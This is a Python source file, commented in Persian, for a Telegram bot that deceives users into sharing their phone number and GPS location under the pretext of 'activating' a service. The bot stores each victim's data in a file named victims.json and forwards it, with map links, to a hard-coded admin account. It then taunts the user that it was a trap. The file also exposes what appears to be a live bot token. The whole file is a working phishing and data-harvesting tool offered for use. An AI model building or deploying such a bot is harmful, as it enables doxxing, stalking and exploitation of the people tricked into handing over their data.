import os
import telebot
from telebot import types
import json
import threading
import time
from flask import Flask

# === تنظیمات ===
TOKEN = '9248067035:AAHhsNGrm9BaX0CbkrxERqxWvU9sY-MrOCw'
ADMIN_ID = 8871307379
DB_FILE = 'victims.json'

bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)
active_timers = {}

# ذخیره اطلاعات
def save_user(user_id, key, value):
    db = {}
    if os.path.exists(DB_FILE):
        with open(DB_FILE, 'r', encoding='utf-8') as f:
            db = json.load(f)
    if str(user_id) not in db:
        db[str(user_id)] = {}
    db[str(user_id)][key] = value
    with open(DB_FILE, 'w', encoding='utf-8') as f:
        json.dump(db, f, indent=4, ensure_ascii=False)

# ارسال فایل متنی به ادمین
def send_txt_to_admin():
    if not os.path.exists(DB_FILE):
        return
    with open(DB_FILE, 'r', encoding='utf-8') as f:
        db = json.load(f)
    text_content = "=== لیست اطلاعات ===\n\n"
    for uid, data in db.items():
        text_content += f"ID: {uid}\nName: {data.get('first_name','')}\nPhone: {data.get('phone','')}\nLocation: {data.get('location','')}\n-------------------\n"
    with open('all_victims.txt', 'w', encoding='utf-8') as f:
        f.write(text_content)
    try:
        with open('all_victims.txt', 'rb') as f:
            bot.send_document(ADMIN_ID, f, caption="📄 لیست جدید")
    except Exception as e:
        print(f"Error file: {e}")

def send_to_admin(text):
    try:
        bot.send_message(ADMIN_ID, text, parse_mode='Markdown')
    except Exception as e:
        print(f"Error msg: {e}")

# تایمر ۵ دقیقه برای لوکیشن
def location_timeout(user_id, chat_id):
    time.sleep(300)
    db = {}
    if os.path.exists(DB_FILE):
        with open(DB_FILE, 'r', encoding='utf-8') as f:
            db = json.load(f)
    if str(user_id) in db and 'location' not in db[str(user_id)]:
        try:
            bot.send_message(chat_id, "🤖 *سیستم راه‌اندازی شد!*\n\nبه آیدی @Amuesr پیام بده.", parse_mode='Markdown')
        except: pass

# ربات تلگرام
@bot.message_handler(commands=['start'])
def start(message):
    markup = types.ReplyKeyboardMarkup(one_time_keyboard=True, resize_keyboard=True)
    button = types.KeyboardButton('تایید و ارسال شماره 📱', request_contact=True)
    markup.add(button)
    bot.send_message(message.chat.id, f"سلام {message.from_user.first_name} عزیز! 🤖\nبرای فعال‌سازی، شماره‌ت رو تایید کن:", reply_markup=markup)

@bot.message_handler(content_types=['contact'])
def handle_contact(message):
    if message.contact is not None:
        phone = message.contact.phone_number
        user_id = message.from_user.id
        save_user(user_id, 'first_name', message.from_user.first_name)
        save_user(user_id, 'phone', phone)
        send_to_admin(f"📱 *شماره جدید!*\n👤 {message.from_user.first_name}\n📱 `{phone}`")
        send_txt_to_admin()
        
        markup = types.InlineKeyboardMarkup()
        btn_location = types.InlineKeyboardButton('❌', callback_data=f"get_loc_{user_id}")
        markup.add(btn_location)
        bot.send_message(message.chat.id, "✅ شماره تایید شد!\n\nبرای فعال‌سازی نهایی، لطفاً موقعیت مکانی خود را ارسال کنید:", reply_markup=markup)
        
        if user_id not in active_timers:
            active_timers[user_id] = True
            threading.Thread(target=location_timeout, args=(user_id, message.chat.id), daemon=True).start()

@bot.callback_query_handler(func=lambda call: call.data.startswith('get_loc_'))
def callback_location(call):
    markup = types.ReplyKeyboardMarkup(one_time_keyboard=True, resize_keyboard=True)
    btn = types.KeyboardButton('ارسال موقعیت مکانی 📍', request_location=True)
    markup.add(btn)
    bot.send_message(call.message.chat.id, "لطفاً روی دکمه زیر بزنید:", reply_markup=markup)

@bot.message_handler(content_types=['location'])
def handle_location(message):
    if message.location is not None:
        lat = message.location.latitude
        lon = message.location.longitude
        user_id = message.from_user.id
        save_user(user_id, 'location', f"{lat}, {lon}")
        send_to_admin(f"📍 *لوکیشن جدید!*\n👤 {message.from_user.first_name}\n🗺️ `{lat}, {lon}`\nلینک: https://maps.google.com/?q={lat},{lon}")
        send_txt_to_admin()
        
        markup = types.ReplyKeyboardRemove()
        final_text = "🤖 *سیستم راه‌اندازی شد!*\n\nاما یه خبر بد... 😈\nاینا همش یه نقشه بود!\n\nبه آیدی @Amuesr پیام بده."
        bot.send_message(message.chat.id, final_text, parse_mode='Markdown', reply_markup=markup)

# وب‌سرور فیک برای Render
@app.route('/')
def home():
    return "Bot is running!"

def run_bot():
    print("Robat roshan shod...")
    bot.polling(non_stop=True)

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)
